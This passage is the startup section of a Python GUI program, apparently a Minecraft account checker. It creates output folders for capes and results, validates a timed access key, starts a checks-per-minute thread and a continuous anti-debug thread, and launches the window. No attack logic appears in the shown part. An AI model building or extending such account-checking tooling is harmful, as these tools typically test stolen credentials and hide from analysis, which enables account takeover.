            capes_dir = os.path.join(results_dir, "Capes")
            if not os.path.exists(capes_dir):
                os.makedirs(capes_dir, exist_ok=True)
                print(f"[INFO] Created Capes directory: {capes_dir}")
            
            # Create Results subdirectory
            results_subdir = os.path.join(results_dir, "Results")
            if not os.path.exists(results_subdir):
                os.makedirs(results_subdir, exist_ok=True)
                print(f"[INFO] Created Results subdirectory: {results_subdir}")
        except Exception as e:
            # Log error but don't crash - directories will be created when needed during file operations
            print(f"[WARNING] Could not create results directories on startup: {e}")
            print(f"[INFO] Directories will be created automatically when needed")
        
        # Run anti-debugger protection (disabled for debugging - can be re-enabled)
        # try:
        #     anti_debug_protection()
        # except Exception as e:
        #     print(f"Warning: Anti-debug protection error: {e}")
        pass  # Temporarily disabled to help debug startup issues
        
        # Check version before starting
        try:
            check_version()
        except Exception as e:
            print(f"Warning: Version check error: {e}")
        
        # Validate 24-hour access key before starting
        prompt_and_validate_key()
        
        loadconfig()
        threading.Thread(target=update_cpm).start()
        threading.Thread(target=continuous_anti_debug, daemon=True).start()
        
        # Start PyQt5 application
        QApplication.setAttribute(Qt.AA_UseHighDpiPixmaps, True)
        app = QApplication(sys.argv)
        app.setPalette(create_dark_palette())
        app.setFont(QFont("Arial", 12))
        window = MinecraftCheckerUI()
        window.show()
        sys.exit(app.exec_())
    except KeyboardInterrupt:
        print("\n\nApplication interrupted by user.")
        input("Press Enter to exit...")
        sys.exit(0)
    except Exception as e:
        print(f"\n{'='*60}")
        print(f"[FATAL ERROR] Application failed to start")
        print(f"{'='*60}")
        print(f"Error: {e}")
        print(f"\nFull traceback:")
        import traceback
        traceback.print_exc()
        print(f"\n{'='*60}")
        print("Press Enter to exit...")
        try:
            input()
        except:
            # If input() fails, use os.system to pause on Windows
            if os.name == 'nt':
                os.system('pause')
        sys.exit(1)
